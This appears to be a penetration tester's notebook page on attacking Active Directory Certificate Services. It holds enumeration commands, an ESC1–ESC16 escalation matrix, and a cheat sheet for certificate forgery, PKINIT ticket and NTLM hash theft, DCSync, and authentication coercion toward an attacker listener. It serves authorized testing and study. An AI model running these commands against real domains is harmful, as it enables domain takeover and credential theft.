# Active Directory Certificate Services (ADCS) Attack

Based on research by Will Schroeder and Lee Christensen (SpecterOps): "Certified Pre-Owned" ESC1–ESC16 and domain escalation via CA abuse. Tools: `certipy`, `Certify`, `PKINITtools`, Impacket.

> **Public notebook:** Use placeholders only. Replace `<DOMAIN>` with the full domain name (for example `<DOMAIN>.<TLD>`). Authorized testing and labs only.

---

## 1. Enumeration

Always start here. Find misconfigured templates and CAs before attempting any ESC.

```bash
certipy find -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -stdout
```

```bash
certipy find -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -vulnerable -stdout
```

```bash
# Save output to a zip (BloodHound, text, JSON)
certipy find -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -vulnerable
```

```powershell
# Certify (Windows)
.\Certify.exe find /vulnerable
.\Certify.exe find /vulnerable /currentuser
.\Certify.exe cas
```

```bash
# NetExec ADCS module
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M adcs
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M adcs -o SERVER=<CA_HOST>
```

```bash
# Manual LDAP query: list all templates
ldapsearch -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<TLD>' \
  '(objectclass=pKICertificateTemplate)' name msPKI-Certificate-Name-Flag msPKI-Enrollment-Flag pkiextendedkeyusage
```

Key flags to look for:

| Flag | Value | Meaning |
|---|---|---|
| `msPKI-Certificate-Name-Flag` | `0x1` (`ENROLLEE_SUPPLIES_SUBJECT`) | Requester can set SAN → ESC1 |
| `msPKI-Enrollment-Flag` | `0x2` (`PEND_ALL_REQUESTS`) | Manager approval required (safe) |
| `pKIExtendedKeyUsage` | Any Purpose OID (or empty) | ESC2 |
| EKU | Certificate Request Agent | ESC3 |
| `CT_FLAG_NO_SECURITY_EXTENSION` | set | ESC9 / ESC16 |

---


## ADCS Attacks Pages

| Category | Covered Techniques | Page |
|---|---|---|
| **Template & ACL Abuses** | ESC1–ESC7, ESC9–ESC10, ESC13–ESC16 | [ADCS Template & ACL Abuses](adcs-templates.md) |
| **Relay & CA Server Attacks** | ESC8, ESC11, ESC12, PKINIT/UnPAC-the-Hash, Golden Certificates | [ADCS Relay & CA Server Attacks](adcs-relay-and-ca.md) |

## 19. Scenario Matrix

| ESC | Condition | Attack Summary | Tool |
|---|---|---|---|
| ESC1 | `ENROLLEE_SUPPLIES_SUBJECT` + auth EKU | Request cert with arbitrary SAN (UPN) | `certipy req` |
| ESC2 | Any Purpose EKU or no EKU | Enroll for any purpose, chain to ESC3 | `certipy req` |
| ESC3 | Certificate Request Agent EKU | Get enrollment agent cert, request on behalf of others | `certipy req` (2 steps) |
| ESC4 | Write ACL on template | Modify template flags, then ESC1 | `certipy template` + `req` |
| ESC5 | Write ACL on PKI AD objects | Modify CA / NTAuth objects | PowerView + `certipy` |
| ESC6 | `EDITF_ATTRIBUTESUBJECTALTNAME2` on CA | Any template request includes SAN | `certipy req` |
| ESC7a | `ManageCertificates` on CA | Approve pending requests | `certipy ca -issue-request` |
| ESC7b | `ManageCA` on CA | Enable the ESC6 flag | `certipy ca -enable-flag` |
| ESC8 | CA HTTP enrollment + NTLM relay | Relay DC auth, get DC cert, DCSync | `certipy relay` + coercion |
| ESC9 | `CT_FLAG_NO_SECURITY_EXTENSION` + `GenericWrite` on user | Change UPN, request cert, auth as privileged user | `certipy account` + `req` |
| ESC10a | StrongBinding = 0 + `GenericWrite` | Same as ESC9 | `certipy account` + `req` |
| ESC10b | CertMappingMethods includes UPN + `GenericWrite` | Map cert to DC$, then DCSync | `certipy account` + `req` |
| ESC11 | CA RPC without encryption + NTLM relay | Relay DC auth over RPC, get DC cert | `certipy relay` (RPC) + coercion |
| ESC12 | Shell on CA server | Direct cert issuance / CA compromise | `certutil` / `certipy ca` |
| ESC13 | OID-to-group link on template | Enroll, TGT includes linked group in PAC | `certipy req` + `auth` |
| ESC14 | `GenericWrite` on user + strong binding | Write `altSecurityIdentities`, map your cert | `bloodyAD` + `certipy auth` |
| ESC15 | Schema v1 template | Override EKU via Application Policies | `certipy req -application-policies` |
| ESC16 | SID security extension disabled on CA | Same as ESC9, UPN-based mapping bypass | `certipy account` + `req` |

---

## 20. Tool Cheat Sheet

```bash
# certipy (primary tool)
pip install certipy-ad

certipy find      # Enumerate ADCS (templates, CAs, vulnerabilities)
certipy req       # Request a certificate
certipy auth      # Authenticate with a PFX → TGT + NTLM
certipy ca        # Manage CA (issue pending, enable flags, backup)
certipy template  # Modify template configuration
certipy account   # Update user attributes (UPN, altSecID)
certipy relay     # NTLM relay listener for ESC8 / ESC11
certipy forge     # Forge cert with stolen CA key
certipy cert      # Inspect / decode a certificate
```

```powershell
# Certify (Windows)
.\Certify.exe find /vulnerable
.\Certify.exe request /ca:<CA_HOST>\<CA_NAME> /template:<TEMPLATE> /altname:<TARGET_USER>

# Rubeus (Windows)
.\Rubeus.exe asktgt /user:<TARGET_USER> /certificate:cert.pfx /ptt
```

```bash
# PKINITtools
gettgtpkinit.py '<DOMAIN>/Administrator' Administrator.ccache -cert-pfx Administrator.pfx
getnthash.py -key <AS_REP_KEY> '<DOMAIN>/Administrator'

# Impacket
impacket-getST        # S4U after getting a machine cert via PKINIT
impacket-secretsdump  # DCSync after obtaining DA creds from ADCS

# Coercion tools
impacket-PetitPotam <ATTACKER_IP> <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
printerbug.py '<DOMAIN>/<USERNAME>:<PASSWORD>'@<TARGET_IP> <ATTACKER_IP>
Coercer coerce --target <TARGET_IP> --listener-ip <ATTACKER_IP> -u '<USERNAME>' -p '<PASSWORD>' -d <DOMAIN>
```

---

## Notes

- **Patching (KB5014754):** Microsoft's May 2022 patch added `StrongCertificateBindingEnforcement`. ESC1 and ESC6 still work if the CA issues certs with the SID extension (most do). ESC9, ESC10, and ESC16 target weak binding scenarios.
- **Audit:** Check the Security event log on the CA server: event ID `4886` (cert requested), `4887` (cert issued), `4888` (cert denied).
- **certipy `-debug`:** Add `-debug` to any certipy command for verbose output when Kerberos or PKINIT fails.
- **RC4 fallback:** If PKINIT fails with AES errors, try `-ldap-scheme ldaps`, or check if RC4 is disabled domain-wide. Some DCs need specific KDC flags.
- **Cleanup:** Restore changed UPNs and templates, and remove created certs, accounts, and relay listeners after testing.

---

## References

- [Certified Pre-Owned](https://posts.specterops.io/certified-pre-owned-d95910965cd2) — Will Schroeder and Lee Christensen
